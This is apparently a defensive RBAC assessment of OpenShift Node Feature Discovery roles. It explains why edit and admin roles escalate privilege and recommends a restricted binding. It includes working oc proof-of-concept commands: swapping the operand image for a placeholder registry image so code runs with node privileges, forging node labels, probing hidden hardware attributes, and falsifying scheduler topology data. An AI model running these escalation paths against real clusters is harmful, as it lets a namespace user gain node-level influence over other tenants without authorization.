# NFD ClusterRole escalation assessment

| Resource / API version | edit | view |
| --- | --- | --- |
| NodeFeatureDiscovery `nfd.openshift.io/v1` | [Escalating](#escalating-nodefeaturediscoveries-nfd-openshift-io-v1) | [Safe](#safe-nodefeaturediscoveries-nfd-openshift-io-v1) |
| NodeFeatureRule `nfd.k8s-sigs.io/v1alpha1` | [Escalating](#escalating-nodefeaturerules-nfd-k8s-sigs-io-v1alpha1) | [Safe](#safe-nodefeaturerules-nfd-k8s-sigs-io-v1alpha1) |
| NodeFeatureRule `nfd.openshift.io/v1alpha1` | [Escalating](#escalating-nodefeaturerules-nfd-openshift-io-v1alpha1) | [Safe](#safe-nodefeaturerules-nfd-openshift-io-v1alpha1) |
| NodeFeature `nfd.k8s-sigs.io/v1alpha1` | [Escalating](#escalating-nodefeatures-nfd-k8s-sigs-io-v1alpha1) | [Safe](#safe-nodefeatures-nfd-k8s-sigs-io-v1alpha1) |
| NodeFeature `nfd.openshift.io/v1alpha1` | [Escalating](#escalating-nodefeatures-nfd-openshift-io-v1alpha1) | [Safe](#safe-nodefeatures-nfd-openshift-io-v1alpha1) |
| NodeFeatureGroup `nfd.k8s-sigs.io/v1alpha1` | [Escalating](#escalating-nodefeaturegroups-nfd-k8s-sigs-io-v1alpha1) | [Safe](#safe-nodefeaturegroups-nfd-k8s-sigs-io-v1alpha1) |
| NodeFeatureGroup `nfd.openshift.io/v1alpha1` | [Escalating](#escalating-nodefeaturegroups-nfd-openshift-io-v1alpha1) | [Safe](#safe-nodefeaturegroups-nfd-openshift-io-v1alpha1) |

The leading table covers namespaced resources in the OpenShift operator manifests,
including the legacy OpenShift NodeFeatureGroup schema described below. Every
`admin` role is **Escalating** because its verbs include `*`.

Cluster-scoped resources (a namespace RoleBinding cannot grant this access):

| Resource / API version | edit | view |
| --- | --- | --- |
| NodeResourceTopology `topology.node.k8s.io/v1alpha1` | [Escalating](#escalating-noderesourcetopologies-topology-node-k8s-io-v1alpha1) | [Safe](#safe-noderesourcetopologies-topology-node-k8s-io-v1alpha1) |
| NodeResourceTopology `topology.node.k8s.io/v1alpha2` | [Escalating](#escalating-noderesourcetopologies-topology-node-k8s-io-v1alpha2) | [Safe](#safe-noderesourcetopologies-topology-node-k8s-io-v1alpha2) |

Assessed on 2026-12-16: **27 roles, 18 Escalating, 9 Safe**. All role definitions
were restored from OLM `main` at `0edd379bca37916f5eea60a98f154084c896f6f9`
before applying metadata. Names and permission rules are unchanged.

Operand: [kubernetes-sigs/node-feature-discovery](https://github.com/kubernetes-sigs/node-feature-discovery),
reviewed first at `131039bddf0949a7fc73de15f61b87df74f52eb2`.
Operator: [openshift/cluster-nfd-operator](https://github.com/openshift/cluster-nfd-operator),
reviewed second at `a8fa2b365d26525deb10098762d3c2ec6d234957`.
For legacy API evidence, also reviewed the indexed OpenShift operand snapshot
[openshift/node-feature-discovery](https://github.com/openshift/node-feature-discovery/blob/e1b4b5093a88f6a56daec2bb05c6c512e1cba727/deployment/base/nfd-crds/nfd-api-crds.yaml)
at `e1b4b5093a88f6a56daec2bb05c6c512e1cba727`. These are source snapshots,
not a claim about which operand version a particular cluster runs.

## Rules and upstream opinions

`security.openshift.io/namespace-escalation` is an annotation with exactly `Safe`
or `Escalating`. Any rule containing the verb `*` is always Escalating, including
when the current CRD has no demonstrated write escalation. Wildcard verbs do not
by themselves grant other resources, subresources, or cluster-admin.

Safe view roles aggregate to `view`, `edit`, and `admin`: all three personas may
read these non-credential resources. Escalating roles have no aggregation labels.
A ClusterRole's name or API-version suffix does not constrain authorization to
that version; Kubernetes RBAC matches API group and resource, not version.

The upstream [Helm aggregation template](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/deployment/helm/node-feature-discovery/templates/clusterrole-aggregate.yaml)
opts into view for NodeFeature, NodeFeatureRule and NodeFeatureGroup, and explicit
(non-wildcard) edit/admin verbs for NodeFeatureGroup. It does not aggregate
NodeFeature or NodeFeatureRule writes or NodeResourceTopology permissions.
The operator's source has no `aggregate-to-*` labels or namespace-escalation
annotations outside vendored code. Its
[editor role](https://github.com/openshift/cluster-nfd-operator/blob/a8fa2b365d26525deb10098762d3c2ec6d234957/config/rbac/nodefeaturediscovery_editor_role.yaml)
is an explicitly bound role, not an endorsement of automatic aggregation.

**Conflicts:** this assessment rejects NodeFeatureGroup write aggregation despite
the upstream Helm opinion: writable feature predicates can expose cluster-wide
node feature membership to a namespace user. Its `admin` wildcard also independently
requires Escalating. Upstream NodeFeatureRule is cluster-scoped, whereas the
[operator CRD](https://github.com/openshift/cluster-nfd-operator/blob/a8fa2b365d26525deb10098762d3c2ec6d234957/manifests/stable/manifests/nfd.k8s-sigs.io_nodefeaturerules.yaml)
is namespaced. Namespaced writes can still feed a controller with node privileges.
We use the more restrictive result and do not infer isolation from a namespace.

The operator's current stable bundle ships `nfd.k8s-sigs.io` NodeFeatureGroups;
its base CSV and the older downstream operand schema also reference
`nfd.openshift.io`. The current operand client registers `nfd.k8s-sigs.io`.
The two groups are distinct APIs, not automatic aliases. Legacy role decisions
retain the restrictive behavior of supported/older consumers; an unserved API
or inactive consumer cannot demonstrate an exploit on that installation.

## Escalating

All nine edit roles (`create`, `update`, `patch`, `delete`) and all nine admin
roles (`*`) belong here. The commands below document reproducible paths in a
disposable, authorized cluster; they were source-checked, not executed against a
cluster. Set `NS`, `INSTANCE`, and `NODE` to an operator-watched namespace, existing
NFD instance, and known worker node. An administrator performs observer commands;
read permissions used for observation are not supplied by the edit-only role.
Admission policies and controller configuration may block an individual example.

<a id="escalating-nodefeaturediscoveries-nfd-openshift-io-v1"></a>

### NodeFeatureDiscovery — nfd.openshift.io/v1

Roles: `nodefeaturediscoveries.nfd.openshift.io-v1-edit` and
`nodefeaturediscoveries.nfd.openshift.io-v1-admin`. Both are **Escalating**.

The [spec](https://github.com/openshift/cluster-nfd-operator/blob/a8fa2b365d26525deb10098762d3c2ec6d234957/api/v1/nodefeaturediscovery_types.go) controls the operand image,
worker configuration, environment variables, tolerations and selectors, label
allowlist, extended-resource labels, taints, topology updater, and pruning.
[getOperandImage](https://github.com/openshift/cluster-nfd-operator/blob/a8fa2b365d26525deb10098762d3c2ec6d234957/internal/controllers/nodefeaturediscovery_reconciler.go)
accepts the spec image, and the [deployment builder](https://github.com/openshift/cluster-nfd-operator/blob/a8fa2b365d26525deb10098762d3c2ec6d234957/internal/deployment/deployment.go)
places it in a Pod running as `nfd-master`. That service account can
[patch/update Nodes and node status](https://github.com/openshift/cluster-nfd-operator/blob/a8fa2b365d26525deb10098762d3c2ec6d234957/config/rbac/master/clusterrole.yaml).
Consequently an editor can substitute code executing with node privileges without
having permission to create that Pod or patch Nodes directly. The image must
provide the configured `nfd-master` executable and pass image admission/pull policy.
Worker host mounts and topology deployment add further exposure; this finding does
not rely on claiming the current worker is a privileged container.

```bash
# Supply a controlled test image containing an instrumented nfd-master executable.
TEST_IMAGE=registry.example.com/assessment/nfd:test
oc -n "$NS" patch nodefeaturediscoveries.nfd.openshift.io "$INSTANCE" \
  --type=merge -p "{\"spec\":{\"operand\":{\"image\":\"$TEST_IMAGE\"}}}"
# Administrator observes the substituted image and privileged service-account identity.
oc -n "$NS" get deployment nfd-master \
  -o jsonpath='{.spec.template.spec.containers[0].image}{"\n"}{.spec.template.spec.serviceAccountName}{"\n"}'
```

The registry address is a placeholder, not an existing image. Restoring the original
image restores reconciliation; no token collection is necessary to show this path.

<a id="escalating-nodefeaturerules-nfd-k8s-sigs-io-v1alpha1"></a>

### NodeFeatureRule — nfd.k8s-sigs.io/v1alpha1

Roles: `nodefeaturerules.nfd.k8s-sigs.io-v1alpha1-edit` and
`nodefeaturerules.nfd.k8s-sigs.io-v1alpha1-admin`. Both are **Escalating**.

`spec.rules` can produce node labels, annotations, extended resources and
(optionally enabled) taints. Match predicates and templates select the affected
nodes and values; they do not impose namespace ownership on Nodes.
The master's [refreshNodeFeatures/updateNodeObject path](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/pkg/nfd-master/nfd-master.go)
writes these outputs with its own node permissions. Label prefix/allowlist checks
limit accepted keys, but permitted feature labels still affect placement across
namespaces. This is indirect node mutation, not unrestricted cluster-admin.

The example targets the namespaced OpenShift CRD. For the standalone upstream
cluster-scoped CRD, omit `-n` and the namespace field.

```bash
oc -n "$NS" create -f - <<EOF
apiVersion: nfd.k8s-sigs.io/v1alpha1
kind: NodeFeatureRule
metadata:
  name: assessment-rule
  namespace: $NS
spec:
  rules:
  - name: assessment-label
    labels:
      feature.node.kubernetes.io/assessment: "true"
    matchFeatures:
    - feature: kernel.version
      matchExpressions:
        major:
          op: Exists
EOF
# Administrator observes the label on matching nodes.
oc get nodes -l feature.node.kubernetes.io/assessment=true
oc -n "$NS" delete nodefeaturerules.nfd.k8s-sigs.io assessment-rule
```

<a id="escalating-nodefeaturerules-nfd-openshift-io-v1alpha1"></a>

### NodeFeatureRule — nfd.openshift.io/v1alpha1

Roles: `nodefeaturerules.nfd.openshift.io-v1alpha1-edit` and
`nodefeaturerules.nfd.openshift.io-v1alpha1-admin`. Both are **Escalating**.

`spec.rules` can produce node labels, annotations, extended resources and
(optionally enabled) taints. Match predicates and templates select the affected
nodes and values; they do not impose namespace ownership on Nodes.
The master's [refreshNodeFeatures/updateNodeObject path](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/pkg/nfd-master/nfd-master.go)
writes these outputs with its own node permissions. Label prefix/allowlist checks
limit accepted keys, but permitted feature labels still affect placement across
namespaces. This is indirect node mutation, not unrestricted cluster-admin.

The operator [copies legacy rules into nfd.k8s-sigs.io](https://github.com/openshift/cluster-nfd-operator/blob/a8fa2b365d26525deb10098762d3c2ec6d234957/internal/controllers/nodefeaturerule_reconciler.go),
including all rule outputs, in the same namespace. The legacy API therefore has
a concrete bridge to the operand; the example requires that reconciler to run.

```bash
oc -n "$NS" create -f - <<EOF
apiVersion: nfd.openshift.io/v1alpha1
kind: NodeFeatureRule
metadata:
  name: assessment-rule
  namespace: $NS
spec:
  rules:
  - name: assessment-label
    labels:
      feature.node.kubernetes.io/assessment: "true"
    matchFeatures:
    - feature: kernel.version
      matchExpressions:
        major:
          op: Exists
EOF
# Administrator observes the label on matching nodes.
oc get nodes -l feature.node.kubernetes.io/assessment=true
oc -n "$NS" delete nodefeaturerules.nfd.openshift.io assessment-rule
```

<a id="escalating-nodefeatures-nfd-k8s-sigs-io-v1alpha1"></a>

### NodeFeature — nfd.k8s-sigs.io/v1alpha1

Roles: `nodefeatures.nfd.k8s-sigs.io-v1alpha1-edit` and
`nodefeatures.nfd.k8s-sigs.io-v1alpha1-admin`. Both are **Escalating**.

The `nfd.node.kubernetes.io/node-name` metadata label targets a Node;
`spec.labels` requests node labels, and `spec.features.flags`, `.attributes` and
`.instances` feed feature rules. The master [merges feature objects and publishes
outputs](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/pkg/nfd-master/nfd-master.go), allowing forged discovery data to
change node labels and downstream decisions. The default upstream restrictions
permit third-party labels; namespace selectors, label restrictions, or disabled
publishing can block this example. Choosing a permitted feature-label prefix does
not require bypassing reserved Kubernetes label protections.

```bash
oc -n "$NS" create -f - <<EOF
apiVersion: nfd.k8s-sigs.io/v1alpha1
kind: NodeFeature
metadata:
  name: assessment-feature
  namespace: $NS
  labels:
    nfd.node.kubernetes.io/node-name: "$NODE"
spec:
  features:
    attributes: {}
    flags: {}
    instances: {}
  labels:
    feature.node.kubernetes.io/assessment: "true"
EOF
# Administrator observes the target node's controller-applied label.
oc get node "$NODE" -o jsonpath='{.metadata.labels.feature\.node\.kubernetes\.io/assessment}{"\n"}'
oc -n "$NS" delete nodefeatures.nfd.k8s-sigs.io assessment-feature
```

<a id="escalating-nodefeatures-nfd-openshift-io-v1alpha1"></a>

### NodeFeature — nfd.openshift.io/v1alpha1

Roles: `nodefeatures.nfd.openshift.io-v1alpha1-edit` and
`nodefeatures.nfd.openshift.io-v1alpha1-admin`. Both are **Escalating**.

The `nfd.node.kubernetes.io/node-name` metadata label targets a Node;
`spec.labels` requests node labels, and `spec.features.flags`, `.attributes` and
`.instances` feed feature rules. The master [merges feature objects and publishes
outputs](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/pkg/nfd-master/nfd-master.go), allowing forged discovery data to
change node labels and downstream decisions. The default upstream restrictions
permit third-party labels; namespace selectors, label restrictions, or disabled
publishing can block this example. Choosing a permitted feature-label prefix does
not require bypassing reserved Kubernetes label protections.

The [legacy schema](https://github.com/openshift/node-feature-discovery/blob/e1b4b5093a88f6a56daec2bb05c6c512e1cba727/deployment/base/nfd-crds/nfd-api-crds.yaml)
has these fields. This example needs an operand that watches this legacy group;
the current upstream client alone does not. A dormant legacy API is not evidence
that granting these persistent RBAC permissions is safe across supported upgrades.

```bash
oc -n "$NS" create -f - <<EOF
apiVersion: nfd.openshift.io/v1alpha1
kind: NodeFeature
metadata:
  name: assessment-feature
  namespace: $NS
  labels:
    nfd.node.kubernetes.io/node-name: "$NODE"
spec:
  features:
    attributes: {}
    flags: {}
    instances: {}
  labels:
    feature.node.kubernetes.io/assessment: "true"
EOF
# Administrator observes the target node's controller-applied label.
oc get node "$NODE" -o jsonpath='{.metadata.labels.feature\.node\.kubernetes\.io/assessment}{"\n"}'
oc -n "$NS" delete nodefeatures.nfd.openshift.io assessment-feature
```

<a id="escalating-nodefeaturegroups-nfd-k8s-sigs-io-v1alpha1"></a>

### NodeFeatureGroup — nfd.k8s-sigs.io/v1alpha1

Roles: `nodefeaturegroups.nfd.k8s-sigs.io-v1alpha1-edit` and
`nodefeaturegroups.nfd.k8s-sigs.io-v1alpha1-admin`. Both are **Escalating**.

`spec.featureGroupRules` contains match predicates, variables and templates;
it has no node-label, taint, image, or command outputs. However, the master
[evaluates those predicates against cluster Nodes and feature data, then writes
matching node names to status.nodes](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/pkg/nfd-master/nfd-master.go).
A subject with group write access plus ordinary group read access can ask new
questions about cluster hardware/attributes it cannot otherwise read, and infer
feature values by varying predicates. This is an information-access escalation,
not node mutation or arbitrary code execution. Current upstream updates status in
the group's namespace; older code used only the master's namespace. A namespace
restriction reduces exposure but cannot be assumed for all assessed versions.

```bash
oc -n "$NS" create -f - <<EOF
apiVersion: nfd.k8s-sigs.io/v1alpha1
kind: NodeFeatureGroup
metadata:
  name: assessment-feature-query
  namespace: $NS
spec:
  featureGroupRules:
  - name: find-cpu-feature
    matchFeatures:
    - feature: cpu.cpuid
      matchExpressions:
        AVX512F:
          op: Exists
EOF
# A principal with group read access can observe matching cluster node names.
oc -n "$NS" get nodefeaturegroups.nfd.k8s-sigs.io assessment-feature-query \
  -o jsonpath='{.status.nodes[*].name}{"\n"}'
oc -n "$NS" delete nodefeaturegroups.nfd.k8s-sigs.io assessment-feature-query
```

The edit-only role lacks get; the exposure arises when combined with the Safe view
role, as it would through built-in edit aggregation. The wildcard admin role
includes both halves and is also Escalating under the unconditional wildcard rule.

<a id="escalating-nodefeaturegroups-nfd-openshift-io-v1alpha1"></a>

### NodeFeatureGroup — nfd.openshift.io/v1alpha1

Roles: `nodefeaturegroups.nfd.openshift.io-v1alpha1-edit` and
`nodefeaturegroups.nfd.openshift.io-v1alpha1-admin`. Both are **Escalating**.

`spec.featureGroupRules` contains match predicates, variables and templates;
it has no node-label, taint, image, or command outputs. However, the master
[evaluates those predicates against cluster Nodes and feature data, then writes
matching node names to status.nodes](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/pkg/nfd-master/nfd-master.go).
A subject with group write access plus ordinary group read access can ask new
questions about cluster hardware/attributes it cannot otherwise read, and infer
feature values by varying predicates. This is an information-access escalation,
not node mutation or arbitrary code execution. Current upstream updates status in
the group's namespace; older code used only the master's namespace. A namespace
restriction reduces exposure but cannot be assumed for all assessed versions.

The [legacy namespaced CRD](https://github.com/openshift/node-feature-discovery/blob/e1b4b5093a88f6a56daec2bb05c6c512e1cba727/deployment/base/nfd-crds/nfd-api-crds.yaml)
defines the same predicate/status shape. The current operator stable bundle does
not install it; the example is conditional on a legacy serving CRD and consuming
master. The current upstream aggregation opinion cannot establish a safer legacy
consumer contract, so the restrictive decision is retained for this role too.

```bash
oc -n "$NS" create -f - <<EOF
apiVersion: nfd.openshift.io/v1alpha1
kind: NodeFeatureGroup
metadata:
  name: assessment-feature-query
  namespace: $NS
spec:
  featureGroupRules:
  - name: find-cpu-feature
    matchFeatures:
    - feature: cpu.cpuid
      matchExpressions:
        AVX512F:
          op: Exists
EOF
# A principal with group read access can observe matching cluster node names.
oc -n "$NS" get nodefeaturegroups.nfd.openshift.io assessment-feature-query \
  -o jsonpath='{.status.nodes[*].name}{"\n"}'
oc -n "$NS" delete nodefeaturegroups.nfd.openshift.io assessment-feature-query
```

The edit-only role lacks get; the exposure arises when combined with the Safe view
role, as it would through built-in edit aggregation. The wildcard admin role
includes both halves and is also Escalating under the unconditional wildcard rule.

<a id="escalating-noderesourcetopologies-topology-node-k8s-io-v1alpha1"></a>

### NodeResourceTopology — topology.node.k8s.io/v1alpha1

Roles: `noderesourcetopologies.topology.node.k8s.io-v1alpha1-edit` and
`noderesourcetopologies.topology.node.k8s.io-v1alpha1-admin`. Both are **Escalating**.

This is a [cluster-scoped topology inventory](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/deployment/base/noderesourcetopologies-crd/noderesourcetopologies.yaml).
`zones` (resource capacity/allocatable/available, costs and attributes),
`topologyPolicies`, and version-dependent top-level `attributes` describe node
resources. A writer can falsify data consumed by a topology-aware scheduler.
The [upstream documentation](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/docs/usage/custom-resources.md) explicitly
identifies schedulers as consumers. A cluster-wide binding can therefore influence
placement of other tenants' workloads. This does not bypass Pod RBAC, SCCs, taints,
or all scheduler filters, and NFD's topology updater may overwrite the false data.
The classification is conservative for clusters with such consumers; NFD alone
publishes this inventory and does not turn it into node privileges.

```bash
# Requires cluster-wide write access and a consumer using NodeResourceTopology.
# Use a disposable node inventory: this replaces the zones list.
oc patch noderesourcetopologies.topology.node.k8s.io "$NODE" --type=merge \
  -p '{"zones":[{"name":"node-0","type":"Node","resources":[{"name":"cpu","capacity":"999","allocatable":"999","available":"999"}]}]}'
# Administrator observes altered scheduler input, not a grant of node RBAC.
oc get noderesourcetopologies.topology.node.k8s.io "$NODE" -o yaml
```

The command uses the server's preferred served version. Both version-suffixed
ClusterRoles authorize the same API group/resource; the risk is identical for
v1alpha1 and v1alpha2. Restore the original inventory after the test. A namespace
RoleBinding alone never grants this cluster-scoped write permission.

<a id="escalating-noderesourcetopologies-topology-node-k8s-io-v1alpha2"></a>

### NodeResourceTopology — topology.node.k8s.io/v1alpha2

Roles: `noderesourcetopologies.topology.node.k8s.io-v1alpha2-edit` and
`noderesourcetopologies.topology.node.k8s.io-v1alpha2-admin`. Both are **Escalating**.

This is a [cluster-scoped topology inventory](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/deployment/base/noderesourcetopologies-crd/noderesourcetopologies.yaml).
`zones` (resource capacity/allocatable/available, costs and attributes),
`topologyPolicies`, and version-dependent top-level `attributes` describe node
resources. A writer can falsify data consumed by a topology-aware scheduler.
The [upstream documentation](https://github.com/kubernetes-sigs/node-feature-discovery/blob/131039bddf0949a7fc73de15f61b87df74f52eb2/docs/usage/custom-resources.md) explicitly
identifies schedulers as consumers. A cluster-wide binding can therefore influence
placement of other tenants' workloads. This does not bypass Pod RBAC, SCCs, taints,
or all scheduler filters, and NFD's topology updater may overwrite the false data.
The classification is conservative for clusters with such consumers; NFD alone
publishes this inventory and does not turn it into node privileges.

```bash
# Requires cluster-wide write access and a consumer using NodeResourceTopology.
# Use a disposable node inventory: this replaces the zones list.
oc patch noderesourcetopologies.topology.node.k8s.io "$NODE" --type=merge \
  -p '{"zones":[{"name":"node-0","type":"Node","resources":[{"name":"cpu","capacity":"999","allocatable":"999","available":"999"}]}]}'
# Administrator observes altered scheduler input, not a grant of node RBAC.
oc get noderesourcetopologies.topology.node.k8s.io "$NODE" -o yaml
```

The command uses the server's preferred served version. Both version-suffixed
ClusterRoles authorize the same API group/resource; the risk is identical for
v1alpha1 and v1alpha2. Restore the original inventory after the test. A namespace
RoleBinding alone never grants this cluster-scoped write permission.

## Safe

All nine view roles grant only `get`, `list`, and `watch` on the named parent
resource. They grant no create/update/patch/delete, no subresource writes, no
Secret reads, no Pod execution and no impersonation or RBAC binding permissions.
Reading these objects does not trigger their write-driven controller effects.
Existing discovery/topology data is intentionally visible under this policy;
Safe means no privilege escalation from the granted read operations, not that
hardware inventory is confidential. Object annotations can contain arbitrary
user-provided text; credentials must not be stored there.

<a id="safe-nodefeaturediscoveries-nfd-openshift-io-v1"></a>

### NodeFeatureDiscovery — nfd.openshift.io/v1

Role: `nodefeaturediscoveries.nfd.openshift.io-v1-view` — **Safe**.

Reading the operand image, configuration, environment references, selectors, tolerations, taint settings, pruning flag and condition status cannot change the deployment or resolve a referenced Secret. EnvVar references expose names/keys, not the Secret values. These fields contain no generated service-account credentials.

<a id="safe-nodefeaturerules-nfd-k8s-sigs-io-v1alpha1"></a>

### NodeFeatureRule — nfd.k8s-sigs.io/v1alpha1

Role: `nodefeaturerules.nfd.k8s-sigs.io-v1alpha1-view` — **Safe**.

Reading match expressions, labels/templates, annotations, variables, taints and extended-resource outputs cannot create or alter a rule. The view role cannot request a new node mutation or change rule precedence; stored rule text is data, not executable by the reader.

<a id="safe-nodefeaturerules-nfd-openshift-io-v1alpha1"></a>

### NodeFeatureRule — nfd.openshift.io/v1alpha1

Role: `nodefeaturerules.nfd.openshift.io-v1alpha1-view` — **Safe**.

Reading match expressions, labels/templates, annotations, variables, taints and extended-resource outputs cannot create or alter a rule. The view role cannot request a new node mutation or change rule precedence; stored rule text is data, not executable by the reader.

<a id="safe-nodefeatures-nfd-k8s-sigs-io-v1alpha1"></a>

### NodeFeature — nfd.k8s-sigs.io/v1alpha1

Role: `nodefeatures.nfd.k8s-sigs.io-v1alpha1-view` — **Safe**.

Reading the target-node label, requested labels and raw flags/attributes/instances reveals discovery inventory. It neither changes that inventory nor feeds new values into rule evaluation. The resource has no credential-bearing field or mechanism to fetch Secrets on a read.

<a id="safe-nodefeatures-nfd-openshift-io-v1alpha1"></a>

### NodeFeature — nfd.openshift.io/v1alpha1

Role: `nodefeatures.nfd.openshift.io-v1alpha1-view` — **Safe**.

Reading the target-node label, requested labels and raw flags/attributes/instances reveals discovery inventory. It neither changes that inventory nor feeds new values into rule evaluation. The resource has no credential-bearing field or mechanism to fetch Secrets on a read.

<a id="safe-nodefeaturegroups-nfd-k8s-sigs-io-v1alpha1"></a>

### NodeFeatureGroup — nfd.k8s-sigs.io/v1alpha1

Role: `nodefeaturegroups.nfd.k8s-sigs.io-v1alpha1-view` — **Safe**.

Reading existing predicates, variables/templates and status.nodes reveals the pre-existing group result. It cannot submit a new predicate or vary a query to probe hidden features, which is why group writes are treated separately. Matching node names are inventory, not credentials; no referenced object is authorized by knowing its name.

<a id="safe-nodefeaturegroups-nfd-openshift-io-v1alpha1"></a>

### NodeFeatureGroup — nfd.openshift.io/v1alpha1

Role: `nodefeaturegroups.nfd.openshift.io-v1alpha1-view` — **Safe**.

Reading existing predicates, variables/templates and status.nodes reveals the pre-existing group result. It cannot submit a new predicate or vary a query to probe hidden features, which is why group writes are treated separately. Matching node names are inventory, not credentials; no referenced object is authorized by knowing its name.

<a id="safe-noderesourcetopologies-topology-node-k8s-io-v1alpha1"></a>

### NodeResourceTopology — topology.node.k8s.io/v1alpha1

Role: `noderesourcetopologies.topology.node.k8s.io-v1alpha1-view` — **Safe**.

Reading topologyPolicies, zones, quantities, distances and attributes reveals hardware/resource inventory. It cannot falsify the data a scheduler consumes, bind a Pod, alter node status, or obtain a credential. ClusterRoleBinding is required for these cluster-scoped reads; a namespace RoleBinding is ineffective.

<a id="safe-noderesourcetopologies-topology-node-k8s-io-v1alpha2"></a>

### NodeResourceTopology — topology.node.k8s.io/v1alpha2

Role: `noderesourcetopologies.topology.node.k8s.io-v1alpha2-view` — **Safe**.

Reading topologyPolicies, zones, quantities, distances and attributes reveals hardware/resource inventory. It cannot falsify the data a scheduler consumes, bind a Pod, alter node status, or obtain a credential. ClusterRoleBinding is required for these cluster-scoped reads; a namespace RoleBinding is ineffective.

## Recommended ClusterRole for explicit cluster-administrator binding

Keep write access out of built-in namespace personas. The following consolidated
role covers the assessed parent resources; bind it only to a group explicitly
managed by cluster administrators. It deliberately uses named verbs and does not
add status/finalizers, secrets, node writes or other resources. The underlying
controller paths still make this role Escalating.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: nfd-escalating-management
  annotations:
    security.openshift.io/namespace-escalation: "Escalating"
rules:
- apiGroups: [nfd.openshift.io]
  resources: [nodefeaturediscoveries, nodefeaturerules, nodefeatures, nodefeaturegroups]
  verbs: [get, list, watch, create, update, patch, delete]
- apiGroups: [nfd.k8s-sigs.io]
  resources: [nodefeaturerules, nodefeatures, nodefeaturegroups]
  verbs: [get, list, watch, create, update, patch, delete]
- apiGroups: [topology.node.k8s.io]
  resources: [noderesourcetopologies]
  verbs: [get, list, watch, create, update, patch, delete]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: nfd-escalating-management
subjects:
- kind: Group
  name: nfd-cluster-administrators
  apiGroup: rbac.authorization.k8s.io
roleRef:
  kind: ClusterRole
  name: nfd-escalating-management
  apiGroup: rbac.authorization.k8s.io
```

An existing cluster administrator can save this block as `nfd-management.yaml` and
apply it with `oc apply -f nfd-management.yaml` after choosing the intended group.
This binds NFD management permissions to that group; it does not grant the built-in
`cluster-admin` role. No aggregation labels belong on this role.

## Validation

The repository's `Makefile` exposes `verify`, `verify-manifests`,
`verify-commits`, and Go unit targets. Static ClusterRoles have no referenced
build/generation target in the root Makefile or scripts, so this metadata and
Markdown change uses targeted checks: parse all 27 YAML files, compare all rules
and names against upstream main, enforce wildcard/aggregation invariants, validate
summary anchors and example YAML against the available CRD schemas, and review
`git diff --check`. No Go runtime code or generated build manifests change.
The exploit commands are documentation, not live-cluster test results.
